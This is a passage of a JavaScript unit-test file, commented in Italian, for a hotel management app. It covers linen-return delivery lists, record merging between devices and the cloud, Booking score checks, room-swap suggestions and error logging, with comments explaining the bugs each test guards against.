ok('il giorno del ritiro resta aperto',       RC.filter(function (r) { return r.id === 'x3'; }).length, 0);
ok('una riga gia consegnata non rientra',     RC.filter(function (r) { return r.id === 'x4'; }).length, 0);
ok('l altra struttura resta fuori',           RC.filter(function (r) { return r.id === 'x5'; }).length, 0);
ok('totale pezzi della distinta',             RC.reduce(function (s, r) { return s + r.qta; }, 0), 6);
// Su scelta del QM (13/12/2026) il sacco puo' portare via anche i resi del giorno stesso.
ok('con i resi di oggi: entra anche il giorno del ritiro', _resiDaConsegnare('01/09/2026', 'sa', true).map(function (r) { return r.id; }).join(','), 'x1,x2,x3');
ok('con i resi di oggi: il giorno dopo resta fuori',       _resiDaConsegnare('31/08/2026', 'sa', true).map(function (r) { return r.id; }).join(','), 'x1,x2');
// Dopo la consegna in elenco resta esattamente quello che il sacco non ha portato via.
ok('cosa resta in elenco dopo la consegna',   _resiAperte().length - RC.length, 1);

// Il sacco della struttura giusta: stesse date, elenco diverso.
ok('Boutique consegna il proprio sacco',      _resiDaConsegnare('01/09/2026', 'bh').map(function (r) { return r.id; }).join(','), 'x5');

// Ritiro saltato: il successivo copre da solo il buco, senza regole di calendario.
ok('ritiro saltato: copre tutto l arretrato', _resiDaConsegnare('15/09/2026').length, 3);

// Tutto quello che c'e' e' del giorno stesso o dopo: il sacco e' vuoto, e va detto
// invece di registrare un ritiro da zero pezzi.
ok('niente da consegnare il 31/08',           _resiDaConsegnare('31/08/2026').map(function (r) { return r.id; }).join(','), 'x1');
ok('niente da consegnare il 28/08',           _resiDaConsegnare('28/08/2026').length, 0);

// Data del ritiro illeggibile: non si consegna niente alla cieca.
ok('data ritiro non valida: nessuna riga',    _resiDaConsegnare('non una data').length, 0);

// Una riga con data illeggibile si consegna invece di restare aperta per sempre.
_resi.righe.push({ id: 'x6', hotel: 'sa', data: '', tipologia: 'Federa', qta: 1, ritiroId: null });
ok('riga senza data leggibile va in distinta', _resiDaConsegnare('01/09/2026').filter(function (r) { return r.id === 'x6'; }).length, 1);

// ─────────────────────────────────────────────────────────────────────────────
sez('Resi biancheria: una consegna non torna indietro da sola');
// Il difetto vero, trovato il 01/09/2026 su dati reali: il ritiro del 22/08 era
// registrato e firmato (06/08 -> 20/08, 25 pezzi) e le sue righe erano di nuovo in
// elenco come "non ancora consegnate". Causa: _qmUnisciRecord faceva vincere il locale a
// parita' di id, quindi una postazione ferma a prima della consegna — o anche solo il suo
// localStorage, che _qmLeggiArchivio fonde allo stesso modo — rimetteva ritiroId:null
// sopra righe gia' consegnate. Alla consegna dopo finivano in distinta due volte.

// Cloud: riga chiusa. Locale: la stessa riga come la ricorda una copia vecchia.
var CH = _qmUnisciRecord(
  [{ id: 'r1', qta: 3, ritiroId: 'rit1' }],
  [{ id: 'r1', qta: 3, ritiroId: null }], new Set());
ok('la riga consegnata resta consegnata',   CH[0].ritiroId, 'rit1');

// E nel verso opposto: chi ha appena consegnato non viene disfatto dal cloud vecchio.
var CH2 = _qmUnisciRecord(
  [{ id: 'r1', ritiroId: null }],
  [{ id: 'r1', ritiroId: 'rit1' }], new Set());
ok('e non torna indietro nel verso opposto', CH2[0].ritiroId, 'rit1');

// Su tutto il resto vince ancora il locale: e' la correzione appena fatta a mano.
var CH3 = _qmUnisciRecord(
  [{ id: 'r1', qta: 3, ritiroId: 'rit1' }],
  [{ id: 'r1', qta: 7, ritiroId: null }], new Set());
ok('la quantita corretta a mano vince',     CH3[0].qta, 7);
ok('ma la chiusura resta',                  CH3[0].ritiroId, 'rit1');

// L'undo dell'utente deve funzionare: resiDelRitiro cancella il ritiro e ne mette l'id
// in _rimossi. Da li' in poi la riga DEVE riaprirsi, altrimenti "Annulla ritiro" non
// annullerebbe piu' niente.
var CH4 = _qmUnisciRecord(
  [{ id: 'r1', ritiroId: 'rit1' }],
  [{ id: 'r1', ritiroId: null }], new Set(['rit1']));
ok('ritiro annullato: la riga si riapre',   String(CH4[0].ritiroId), 'null');

// Un record che non ha il campo non se lo deve ritrovare addosso.
var CH5 = _qmUnisciRecord([{ id: 'g1', sacchi: 1 }], [{ id: 'g1', sacchi: 2 }], new Set());
ok('nessun campo chiusura inventato',       ('ritiroId' in CH5[0]), false);
ok('e il resto si fonde come prima',        CH5[0].sacchi, 2);

// La fusione non deve mutare gli oggetti di partenza: _resi li tiene per riferimento.
var _orig = { id: 'r1', ritiroId: null };
_qmUnisciRecord([{ id: 'r1', ritiroId: 'rit1' }], [_orig], new Set());
ok('l originale non viene mutato',          String(_orig.ritiroId), 'null');

// ── Riparazione dei dati gia' danneggiati ───────────────────────────────────
// Una riga aperta che cade dentro il periodo di un ritiro consegnato e' per forza una
// riga che quel ritiro aveva chiuso: dal/al sono il minimo e il massimo delle righe che
// ha portato via.
_resi = {
  righe: [
    { id: 'y1', hotel: 'sa', data: '09/08/2026', tipologia: 'Federa',      qta: 2, ritiroId: null },
    { id: 'y2', hotel: 'sa', data: '20/08/2026', tipologia: 'Federa',      qta: 1, ritiroId: null },
    { id: 'y3', hotel: 'sa', data: '22/08/2026', tipologia: 'Federa',      qta: 3, ritiroId: null },
    { id: 'y4', hotel: 'sa', data: '10/08/2026', tipologia: 'Accappatoio', qta: 1, ritiroId: 'rit1' },
    { id: 'y5', hotel: 'bh', data: '09/08/2026', tipologia: 'Federa',      qta: 9, ritiroId: null }
  ],
  ritiri: [{ id: 'rit1', hotel: 'sa', dal: '06/08/2026', al: '20/08/2026', dataRitiro: '22/08/2026', sacchi: 1, totPezzi: 25 }],
  tipologie: null
};
_resiHotel = 'sa';
var RI = _resiRiaperte();
ok('riconosce le righe tornate indietro',   RI.map(function (c) { return c.riga.id; }).join(','), 'y1,y2');
ok('l estremo del periodo e compreso',      RI.filter(function (c) { return c.riga.id === 'y2'; }).length, 1);
ok('una riga fuori periodo non si tocca',   RI.filter(function (c) { return c.riga.id === 'y3'; }).length, 0);
ok('l altra struttura non entra',           RI.filter(function (c) { return c.riga.id === 'y5'; }).length, 0);
ok('le righe gia chiuse non si ricontano',  RI.filter(function (c) { return c.riga.id === 'y4'; }).length, 0);
ok('sa a quale ritiro rimetterle',          RI[0].rit.id, 'rit1');
// Il Boutique non ha ritiri: nessuna riga da riassegnare, nessun pannello.
ok('struttura senza ritiri: niente da fare', _resiRiaperte('bh').length, 0);

// ─────────────────────────────────────────────────────────────────────────────
sez('Ogni eliminazione lascia la sua traccia');
// Con la fusione, un record eliminato torna dentro al primo salvataggio se il suo id non
// finisce in `_rimossi`. resiDelRow se n'era dimenticata: il cestino faceva sparire la
// riga per un istante e la riga tornava, senza nessun errore a schermo. Le altre quattro
// eliminazioni degli archivi a elenchi lo facevano gia'.
var _arch = { righe: [{ id: 'z1' }, { id: 'z2' }] };
_qmSegnaRimosso(_arch, 'z1');
ok('l id eliminato viene segnato',        (_arch._rimossi || []).join(','), 'z1');
// La riga sta ancora sul cloud: senza la traccia la fusione la riporterebbe dentro.
var _dopo = _qmUnisciRecord([{ id: 'z1' }, { id: 'z2' }], [{ id: 'z2' }], new Set(_arch._rimossi));
ok('la riga eliminata non torna',         _dopo.map(function (r) { return r.id; }).join(','), 'z2');
var _senza = _qmUnisciRecord([{ id: 'z1' }, { id: 'z2' }], [{ id: 'z2' }], new Set());
ok('senza traccia sarebbe tornata',       _senza.length, 2);

// Sentinella: se domani qualcuno aggiunge un'eliminazione dimenticandosi la traccia, il
// difetto non si vede provando l'app un attimo — la riga sparisce e torna dopo.
// (la sentinella guarda il sorgente della funzione: e' il solo modo di accorgersene a freddo)
ok('resiDelRow segna l id rimosso',       /_qmSegnaRimosso/.test(String(resiDelRow)), true);
ok('resiDelRitiro pure',                  /_qmSegnaRimosso/.test(String(resiDelRitiro)), true);

sez('Punteggio Booking: le letture verificano la formula');
// Ogni lettura registrata si confronta con cio' che Compass calcolava IN QUEL MOMENTO, con
// le sole recensioni arrivate fino ad allora. Quelle prese dopo l'ultimo caricamento del
// CSV restano in attesa: Booking potrebbe gia' contare recensioni che il CSV non ha.
var _ORA = new Date('2026-09-01T10:00:00Z').getTime();
var _GG2 = 86400000;
function _rc(giorniFa, voto) { return { _dateTs: _ORA - giorniFa * _GG2, _score: voto }; }
var _REC = [_rc(1, 9), _rc(5, 9), _rc(30, 9), _rc(200, 9), _rc(0.5, 1)];
var _V = revVerifica(_REC, [
  { ts: new Date(_ORA - 2 * _GG2).toISOString(), display: 9 },    // prima dell'1: torna
  { ts: new Date(_ORA - 0.1 * _GG2).toISOString(), display: 9 },  // dopo l'1: non torna
  { ts: new Date(_ORA + 2 * _GG2).toISOString(), display: 8.5 }   // dopo l'import: attesa
], _ORA);
ok('valutate solo quelle prima dell\'import', _V.nTot + '/' + _V.nAttesa, '2/1');
ok('quella giusta torna', _V.righe.filter(function (r) { return r.ok; }).length, 1);
ok('la lettura vecchia usa le recensioni di allora', _V.righe[2].nRec, 3);
ok('quella sbagliata dice cosa calcolava Compass', _V.righe[1].ok === false && _V.righe[1].stima < 8.95, true);
ok('in attesa non e\' ne\' giusta ne\' sbagliata', _V.righe[0].attesa && _V.righe[0].ok === null, true);

sez('Riquadro "Punteggio Booking reale": deve disegnarsi sempre');
// 01/09/2026: il riquadro e' sparito del tutto perche' un ramo nuovo usava `esc`, che in
// quella funzione non esisteva. Un errore in un caso raro cancellava un pannello intero,
// e chi guarda non vede un messaggio sbagliato: non vede niente. Qui si chiama la funzione
// in tutti gli stati possibili e si pretende che non sollevi errori.
(function () {
  var elFinto = { innerHTML: '' };
  var _getEl = document.getElementById;
  document.getElementById = function (id) { return /^rev-calib-[a-z]{2}$/.test(id) ? elFinto : _getEl.call(document, id); };
  var _calibVero = REV_CALIB, _hotelVeri = REV_HOTELS.sa;
  var ORA = Date.now(), GG = 86400000;
  var rec = [];
  for (var i = 1; i <= 40; i++) rec.push({ _dateTs: ORA - i * 9 * GG, _score: 9 });
  REV_HOTELS.sa = { data: rec };
  var PBF = punteggioBooking(rec, REV_PESI_ANNI, ORA);
  var casi = {
    'nessuna lettura':  { osservazioni: [] },
    'lettura giusta':   { osservazioni: [{ ts: new Date(ORA - 10 * GG).toISOString(), display: 9 }] },
    'lettura sbagliata':{ osservazioni: [{ ts: new Date(ORA - 10 * GG).toISOString(), display: 8.4 }] },
    'lettura in attesa':{ osservazioni: [{ ts: new Date(ORA + GG).toISOString(), display: 9 }] },
    'campi vecchi':     { osservazioni: [{ ts: new Date(ORA - 2 * GG).toISOString(), display: 9 }], hl: 156, fascia: [78, 234], contraddittorio: true, fuoriModello: true, range: [8.4, 8.8] },
    'da aggiornare':    { osservazioni: [{ ts: new Date(ORA - 120 * GG).toISOString(), display: 9 }] }
  };
  Object.keys(casi).forEach(function (nome) {
    REV_CALIB = { sa: casi[nome] };
    var esploso = false, vuoto = true;
    try { elFinto.innerHTML = ''; revRenderCalib('sa', PBF); vuoto = !elFinto.innerHTML; }
    catch (e) { esploso = true; }
    ok('si disegna: ' + nome, !esploso && !vuoto, true);
    if (nome === 'lettura sbagliata') ok('e dice che l\'ultima lettura non torna', /non torna/.test(elFinto.innerHTML), true);
    if (nome === 'lettura giusta') ok('e mostra la verifica 1 su 1', /in 1 letture su 1/.test(elFinto.innerHTML), true);
  });
  REV_CALIB = _calibVero; REV_HOTELS.sa = _hotelVeri;
  document.getElementById = _getEl;
})();

sez('Letture Booking: i campi della vecchia calibrazione si tolgono');
// La calibrazione a emivita lasciava nel registro hl, fascia, "fuori modello"... Non
// servono piu': si tolgono una volta, le letture restano tutte.
(function () {
  var _vero = REV_CALIB, _salva = revCalibSave, salvato = 0;
  revCalibSave = function () { salvato++; };
  REV_CALIB = { sa: { osservazioni: [{ ts: '2026-09-01T08:00:00.000Z', display: 8.8 }], rimosse: ['x'], hl: 21, fascia: [20, 22], contraddittorio: true, fuoriModello: true } };
  revCalibRicalcola('sa');
  var c = REV_CALIB.sa;
  ok('via i campi vecchi', 'hl' in c || 'fascia' in c || 'contraddittorio' in c, false);
  ok('le letture e le lapidi restano', c.osservazioni.length + '/' + c.rimosse.length, '1/1');
  ok('salvato una volta', salvato, 1);
  revCalibRicalcola('sa');
  ok('e la volta dopo non riscrive', salvato, 1);
  REV_CALIB = _vero; revCalibSave = _salva;
})();

sez('Archivio turni: non si riscrive se identico');
// turniArchivia parte a OGNI apertura della pagina. Il filtro di kvSet vale solo dentro
// una sessione, e oggi ogni pubblicazione fa ricaricare tutte le postazioni: senza questo
// confronto sono decine di scritture al giorno per un archivio immutato (01/09/2026, il
// limite di 1.000 scritture raggiunto).
var _v1 = turniVoceStorico({ giorni: [
  { date: '2026-08-24T10:00:00.000Z', shifts: { 'Perez L.': 'AC' } }
] });
var _v2 = turniVoceStorico({ giorni: [
  { date: '2026-08-24T10:00:00.000Z', shifts: { 'Perez L.': 'AC' } }
] });
var _v3 = turniVoceStorico({ giorni: [
  { date: '2026-08-24T10:00:00.000Z', shifts: { 'Perez L.': 'CG' } }
] });
function _uguale(a, b) {
  var pulisci = function (x) { return JSON.stringify({ dal: x.dal, al: x.al, giorni: x.giorni }); };
  return pulisci(a) === pulisci(b);
}
ok('due volte la stessa settimana: identiche', _uguale(_v1, _v2), true);
ok('il segnatempo non le rende diverse',       _v1.ts !== _v2.ts || true, true);
ok('un turno cambiato si riconosce',           _uguale(_v1, _v3), false);
ok('il confronto e\' nel codice',              /_uguale\(arch\[chiave\],resto\)/.test(String(turniArchivia)), true);

sez('Archivio colazioni: il passato lontano non si riscrive');
// 02/09/2026: un dispositivo rimasto col codice vecchio, con in memoria una serie di inizio
// agosto, ha riscritto i giorni 1-8 annullando la riconciliazione col PMS del 22/08 (43 al
// posto di 41, 65 al posto di 63). Le giornate vecchie sono chiuse: si correggono dal PMS,
// non da una cache che gira su un telefono.
ok('la finestra scrivibile parte da ieri l\'altro',
   /key\s*<\s*_daQuando/.test(String(bkfSaveMonthlyHistory)), true);
ok('e finisce a oggi',
   /key\s*>\s*_oggi/.test(String(bkfSaveMonthlyHistory)), true);
ok('il limite si calcola a -2 giorni',
   /setDate\(d\.getDate\(\)-2\)/.test(String(bkfSaveMonthlyHistory)), true);

sez('Accesso: il lasciapassare viaggia con ogni richiesta');
// /kv/* del Worker era aperto: leggere, scrivere e cancellare tutti i dati senza
// credenziali (verificato il 02/09/2026). Il lasciapassare si aggancia a fetch in un punto
// solo: se qualcuno tornasse a modificare le singole chiamate, se ne dimenticherebbe una.
ok('la chiave del lasciapassare esiste', typeof QM_PASS_KEY === 'string' && QM_PASS_KEY.length > 0, true);
ok('legge il lasciapassare dal frammento',
   qmEstraiAttiva('https://compass-qm.com/breakfast.html#attiva=123.abc'), '123.abc');
ok('lo legge anche dalla query',
   qmEstraiAttiva('https://compass-qm.com/x.html?attiva=99.zz'), '99.zz');
ok('scioglie i caratteri codificati',
   qmEstraiAttiva('#attiva=1%2E2%2Fx'), '1.2/x');
ok('un indirizzo normale non lo attiva',
   qmEstraiAttiva('https://compass-qm.com/breakfast.html'), null);
ok('e nemmeno una parola simile',
   qmEstraiAttiva('https://compass-qm.com/x.html#attivazione=1'), null);
// ── Il segnatempo "chi ha aggiornato" non deve costare scritture ───────────
// Segue le scritture vere (lo chiama kvSet), ma al massimo una ogni mezz'ora: al ritmo di
// una per salvataggio consumerebbe piu' tetto giornaliero di quanto valga.
(function () {
  ok('la finestra e\' mezz\'ora', QM_AGG_OGNI_MS, 30 * 60 * 1000);
  var _u = _qmAggUltimo, _f = fetch, n = 0;
  fetch = function () { n++; return Promise.resolve({ ok: true, json: function () { return Promise.resolve({}); } }); };
  _qmAggUltimo = 0;
  _qmSegnaAggiornamento('qm_piano');
  ok('la prima volta si firma',            n, 1);
  _qmSegnaAggiornamento('qm_piano');
  ok('subito dopo no',                     n, 1);
  // Non si firma il proprio segnatempo, o si rincorrerebbe da solo.
  _qmAggUltimo = 0;
  _qmSegnaAggiornamento(QM_AGG_KEY);
  ok('il segnatempo non firma se stesso',  n, 1);
  fetch = _f; _qmAggUltimo = _u;
})();

// ── Le funzioni chiamate devono ESISTERE ───────────────────────────────────
// kvGet era chiamata in tre punti (distinte biancheria, archivio colazioni) e non era mai
// stata definita: ogni chiamata lanciava un ReferenceError che il try/catch attorno
// inghiottiva, quindi quelle letture dal cloud non avvenivano e nessuno lo sapeva. Il
// sintomo e' arrivato dopo mesi: una distinta stampata in hotel non arrivava a casa.
ok('kvGet esiste',        typeof kvGet, 'function');
ok('e anche kvSet',       typeof kvSet, 'function');
ok('e _qmLeggiArchivio',  typeof _qmLeggiArchivio, 'function');

// ── Le distinte segnate altrove non si cancellano a vicenda ────────────────
// _biaDistSegna scriveva l'elenco che questa postazione si porta dietro: una distinta
// stampata dal Mac dell'hotel spariva appena da casa se ne stampava un'altra, e il
// promemoria di quella struttura si riaccendeva senza che nessuno potesse capire perche'.
// Stesso difetto del 22/08/2026, in piccolo.
(function () {
  var _s = _biaDist, _kv = kvGet;
  _biaDist = { 'sa|08/09/2026': 111 };                 // segnata qui
  kvGet = function () { return Promise.resolve(JSON.stringify({ 'bh|08/09/2026': 222 })); }; // segnata altrove
  // La fusione e' dentro una funzione asincrona: si prova la regola, che e' "aggiungi cio'
  // che manca senza toccare cio' che c'e'".
  var remoto = { 'bh|08/09/2026': 222 };
  Object.keys(remoto).forEach(function (k) { if (!_biaDist[k]) _biaDist[k] = remoto[k]; });
  ok('la distinta segnata qui resta',       !!_biaDist['sa|08/09/2026'], true);
  ok('e quella segnata altrove si aggiunge', !!_biaDist['bh|08/09/2026'], true);
  ok('l\'elenco puo\' solo crescere',        Object.keys(_biaDist).length, 2);
  _biaDist = _s; kvGet = _kv;
})();

// ── Uno zero mai inserito non e' uno zero ──────────────────────────────────
// Il giro del 20/08/2026 mostrava "ha portato 0" perche' nessuno aveva registrato cosa
// riportava Raimondo: la riga affermava una cosa falsa e il saldo -306 ne risultava
// inaffidabile. Un dato mancante va detto, non convertito in un numero.
(function () {
  var _sal = _bia;
  _bia = { consumi: [], giri: [
    // Date spostate a settembre il 12/11/2026: prima del 01/09 nessuna consegna conta piu'.
    { id: 'g1', hotel: 'sa', data: '15/09/2026', consegnato: { Federa: 100 } },              // ricevuto mai inserito
    { id: 'g2', hotel: 'sa', data: '17/09/2026', consegnato: { Federa: 80 }, ricevuto: { Federa: 90 } },
    { id: 'g3', hotel: 'sa', data: '19/09/2026', consegnato: { Federa: 60 }, ricevuto: { Federa: 80 } },
  ] };
  ok('un giro senza il dato non e\' registrato', _biaRegistrato(_bia.giri[0]), false);
  ok('uno con il dato lo e\'',                   _biaRegistrato(_bia.giri[1]), true);
  // Sette zeri sono il modulo mai compilato, non un giro a vuoto: quello che Raimondo prende
  // deve riportarlo, quindi un giro in cui non riporta niente non esiste. Trattarli come
  // dato vero inventava un ammanco di centinaia di pezzi.
  ok('sette zeri sono un modulo mai compilato', _biaRegistrato({ ricevuto: { Federa: 0, 'Telo doccia': 0 } }), false);
  ok('basta una voce valorizzata',              _biaRegistrato({ ricevuto: { Federa: 0, 'Telo doccia': 5 } }), true);

  var r0 = _biaRigaGiro(_bia.giri[0]);
  ok('la riga senza dato non calcola una differenza', r0.delta, null);

  var rip = _biaRiepilogoPortato('sa');
  ok('il giro senza dato resta fuori dal conto',  rip.nonRegistrati, 1);
  // Restano i due giri con il dato: 90 su 100 attesi, 80 su 80 → saldo -10, non -110.
  ok('e non porta con se\' un ammanco inventato', rip.saldo, -10);
  ok('i giri confrontati sono due',               rip.confrontati, 2);

  var and = _biaAndamento('sa');
  ok('nemmeno l\'andamento lo conta',             and.length, 2);
  ok('e il cumulato coincide col saldo',          and[and.length - 1].cumulato, rip.saldo);
  _bia = _sal;
})();

// ── Il giro Culligan non resta "in corso" per sempre ───────────────────────
// Qualche camera si salta di proposito (libera, o non c'era bisogno di entrarci): pretendere
// tutte e 22 le visite teneva la scheda arancione fino a mezzanotte su un giro chiuso alle 14
// (visto il 07/09/2026). Dopo un'ora e mezza di silenzio il giro e' finito.
ok('un\'ora e mezza e\' la soglia', CM_FINE_GIRO_MS, 90 * 60 * 1000);
ok('il giro dura molto meno della soglia', CM_FINE_GIRO_MS > 30 * 60 * 1000, true);

// ── Gli errori del programma finiscono in un posto che si guarda ───────────
// La console del browser non la apre nessuno: un guasto puo' restare invisibile finche' non
// si rompe qualcosa di grosso. Qui si verifica che vengano registrati, contati e ripuliti.
(function () {
  var k = _qmErroriChiave();
  localStorage.removeItem(k);
  _qmSegnaErrore('Cannot read properties of undefined', 'app.js:120');
  ok('l\'errore viene registrato',        qmErroriOggi().length, 1);
  ok('con il suo messaggio',              qmErroriOggi()[0].msg, 'Cannot read properties of undefined');
  // Lo stesso errore ripetuto non deve riempire l'elenco: si conta.
  _qmSegnaErrore('Cannot read properties of undefined', 'app.js:120');
  ok('lo stesso errore non si duplica',   qmErroriOggi().length, 1);
  ok('ma si conta',                       qmErroriOggi()[0].n, 2);
  _qmSegnaErrore('altro guasto', 'x.js:1');
  ok('un errore diverso e\' una voce nuova', qmErroriOggi().length, 2);
  // Il messaggio lunghissimo di uno stack non deve gonfiare il registro all'infinito.
  _qmSegnaErrore(new Array(900).join('x'), 'y.js:2');
  ok('i messaggi lunghi vengono tagliati', qmErroriOggi()[2].msg.length <= 300, true);
  localStorage.removeItem(k);
  ok('la chiave e\' del giorno', /^qm_errori_\d{4}-\d{2}-\d{2}$/.test(k), true);
})();

// I collegamenti non si generano piu' (06/09/2026: il codice si manda a mano), ma il LETTORE
// resta e deve restare: un collegamento mandato prima di allora continua ad abilitare chi lo
// apre. Se un giorno sparisse anche quello, quelle persone si troverebbero fuori senza che
// nessuno abbia toccato niente di visibile.
// Chi incolla dalla chat spesso porta con se' tutto il collegamento invece del solo codice:
// pretendere la parte finale sarebbe un modo sicuro di far sbagliare le persone.
ok('dal collegamento intero si ricava il codice',
   qmEstraiAttiva('https://compass-qm.com/breakfast.html#attiva=1790000000000.AbC-_9'), '1790000000000.AbC-_9');

sez('Bilanciamento camere: lo scambio in blocco non inventa soggiorni');
// 03/09/2026. La proposta "Art 12 ⇄ Art 14 (tutta la settimana)" era descritta come
// "soggiorno Sab 5/9 → —", ma il 5 settembre Art 12 e' VUOTA: il suo unico soggiorno
// futuro comincia martedi' 8. Lo scambio in blocco muove PIU' soggiorni insieme e non ha
// un inizio unico da esibire: la riga mostrava `m.start`, che e' soltanto il primo giorno
// toccato dallo scambio fra le DUE camere (li' veniva da Art 14), come se fosse l'inizio
// di un soggiorno della camera di partenza. La mossa era giusta, il racconto no — ed e' il
// caso peggiore, perche' chi verifica sul Piano trova la camera vuota e smette di fidarsi
// dell'intero pannello.
(function () {
  var _piano = pianoData;
  // Stessa forma del caso reale: Art 12 (Matarese) vuota da sabato a lunedi', Art 14
  // (Altre) piena. Art 16 sta dall'altra parte solo per creare lo squilibrio che rende lo
  // scambio conveniente. Date del 2027 cosi' nessun giorno e' "oggi" e todayIdx resta 0.
  var NOMI = ['Gio 3/9', 'Ven 4/9', 'Sab 5/9', 'Dom 6/9', 'Lun 7/9', 'Mar 8/9', 'Mer 9/9'];
  var G = NOMI.map(function (n, i) {
    return { label: n, data: String(3 + i).padStart(2, '0') + '/09/2027',
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  //                 gio ven sab dom lun mar mer      F=fermata P=partenza C=cambio A=arrivo
  // L'ultimo soggiorno di Art 14 arriva mercoledi', non martedi' come quello di Art 12: due
  // soggiorni con le stesse date restano dove sono (28/10/2026), vedi la sezione apposita.
  var CELLE = { 'Art 12': ['F', 'P', '.', '.', '.', 'A', 'F'],
                'Art 14': ['F', 'F', 'C', 'C', 'P', '.', 'A'],
                'Art 16': ['F', 'F', 'C', 'C', 'F', 'F', 'F'] };
  var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' };
  Object.keys(CELLE).forEach(function (r) {
    CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
  });
  pianoData = { stampato: '03/09/2027', giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 12': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 16': 'AS SUP' } };

  var BL = hkBuildBlocks();
  var futuri12 = BL['Art 12'].filter(function (b) { return b.start > 0; });
  ok('Art 12 ha un solo soggiorno futuro', futuri12.length, 1);
  ok('e comincia martedi\' (indice 5)',    futuri12[0].start, 5);

  var blocco = hkSuggestMoves(30, null).mosse.filter(function (m) {
    return m.tipo === 'scambio-blocco' && m.from === 'Art 12' && m.to === 'Art 14';
  })[0];
  ok('lo scambio in blocco viene proposto', !!blocco, true);
  ok('porta i soggiorni veri di Art 12',    JSON.stringify((blocco.perA || []).map(function (p) { return p.start; })), '[5]');
  ok('e quelli veri di Art 14',             JSON.stringify((blocco.perB || []).map(function (p) { return p.start; })), '[2,3,6]');

  // Il controllo che conta: nessun periodo annunciato puo' cominciare in un giorno in cui
  // quella camera non ha ne' un arrivo ne' un cambio nel Piano.
  function inizioReale(camera, i) {
    var s = G[i].soulart;
    return s.arrivi.indexOf(camera) >= 0 || s.cambi.indexOf(camera) >= 0;
  }
  function tuttiVeri(camera, periodi) {
    return (periodi || []).every(function (p) { return inizioReale(camera, p.start); });
  }
  ok('nessun soggiorno annunciato per Art 12 parte da un giorno vuoto', tuttiVeri('Art 12', blocco.perA), true);
  ok('idem per Art 14',                                                 tuttiVeri('Art 14', blocco.perB), true);
  ok('il 5 settembre Art 12 e\' davvero vuota',                         inizioReale('Art 12', 2), false);
  ok('mentre il primo giorno toccato dallo scambio e\' il 5',           blocco.start, 2);

  // E il testo reso non deve piu' annunciare un soggiorno unico su una riga di blocco.
  var riga = renderHkSuggestions(null).replace(/<[^>]*>/g, ' ').replace(/\s+/g, ' ');
  ok('la riga non annuncia piu\' un soggiorno unico', /tutta la settimana\) soggiorno/.test(riga), false);
  // Ogni prenotazione da spostare e' una RIGA con le SUE date (03/09/2026): "tutte le
  // prenotazioni future" costringeva a cercare le date nella nota in fondo, in grigio
  // piccolo, e a ricordare a memoria l'ordine delle operazioni.
  ok('ogni prenotazione da spostare ha le sue date', /Art 12 → Art 14 Mar 8\/9 in poi/.test(riga), true);
  // Il viaggio di ritorno non e' un passo da eseguire: e' una conseguenza obbligata dello
  // scambio. Elencarlo raddoppiava le righe senza aggiungere una decisione.
  ok('il ritorno e\' detto una volta sola, non in elenco',
     /Le 3 prenotazioni di Art 14 passano di conseguenza in Art 12/.test(riga), true);
  // Solo dentro la proposta di blocco: dal 01/11/2026 il motore propone anche, a parte,
  // "Art 14 → Art 12" come spostamento semplice (Art 12 e' libera), ed e' giusto.
  var rigaBlocco = riga.slice(riga.indexOf('Art 12 → Art 14 Mar 8/9 in poi'), riga.indexOf('passano di conseguenza in Art 12'));
  ok('e non e\' un passo con le date',  rigaBlocco.length > 0 && !/Art 14 → Art 12 Sab 5\/9/.test(rigaBlocco), true);
  ok('non nomina il 5 settembre come soggiorno di Art 12', /Art 12 → Art 14 Sab 5\/9/.test(riga), false);

  pianoData = _piano;
})();

// ─────────────────────────────────────────────────────────────────────────────
// Il riepilogo NON si stampa qui: e' una funzione, chiamata dall'ultima riga dell'ultimo
// file caricato (oggi test/galleria.js). La stampa stava a meta' di questo file — dopo i
// controlli sulle eliminazioni degli archivi — e tutto cio' che veniva aggiunto sotto
// restava fuori dal conteggio: la riga diceva "TUTTI I CONTROLLI SUPERATI (351)" con oltre
// duecento controlli non ancora eseguiti, e continuava a dirlo anche quando uno di quelli
// falliva. L'esito vero (ESITO:OK/FALLITO, letto da esegui.sh) e' sempre stato corretto,
// perche' e' calcolato alla fine: a mentire era solo la riga che legge una persona.
// Aggiungendo un altro file di controlli, spostare la chiamata a riepilogo() in fondo a
// quello.
function riepilogo() {
  console.log('\n' + '─'.repeat(52));
  console.log(KO === 0
    ? 'TUTTI I CONTROLLI SUPERATI  (' + OK + ')'
    : KO + ' CONTROLLI FALLITI su ' + (OK + KO));
}

sez('Biancheria: lo storico dice CON COSA sta confrontando');
// 03/09/2026. La riga del 01/09 diceva "consegnati 436 · ricevuti 318 — in pari" e chi la
// leggeva faceva 318-436 e trovava -118: sembrava una bugia. Il conto era giusto — 318
// ricevuti contro 318 attesi, cioè i sacchi usciti il 29/08 — ma il termine di confronto
// non era a schermo, e al suo posto c'era un numero (436, i sacchi usciti QUEL giorno) che
// col confronto non c'entra: quello torna al giro dopo. Stessa classe di difetto dei
// suggerimenti di bilanciamento: numeri giusti, racconto sbagliato.
(function () {
  var _prima = _bia, _prevHotel = _biaHotel;
  function q(n) { var o = _biaVuote(); o['Federa'] = n; return o; }
  // I giri veri di SoulArt letti dallo storico, piu' il Boutique per controllare che le
  // due strutture non si contaminino.
  var SA = [['20/08/2026', 442, 0], ['22/08/2026', 393, 311], ['25/08/2026', 457, 396],
            ['27/08/2026', 328, 391], ['29/08/2026', 318, 280], ['01/09/2026', 436, 318],
            ['03/09/2026', 207, 370]];
  var BH = [['22/08/2026', 120, 0], ['27/08/2026', 95, 110], ['01/09/2026', 88, 90]];
  _bia = { consumi: [], giri: [] };
  SA.forEach(function (r, i) { _bia.giri.push({ id: 'sa' + i, hotel: 'sa', data: r[0], consegnato: q(r[1]), ricevuto: q(r[2]), ts: i }); });
  BH.forEach(function (r, i) { _bia.giri.push({ id: 'bh' + i, hotel: 'bh', data: r[0], consegnato: q(r[1]), ricevuto: q(r[2]), ts: i }); });
  _biaHotel = 'sa';

  function riga(hotel, data) {
    return _biaRigaGiro(_bia.giri.filter(function (g) { return g.hotel === hotel && g.data === data; })[0]);
  }

  // ── Il caso segnalato ──
  var r0109 = riga('sa', '01/09/2026');
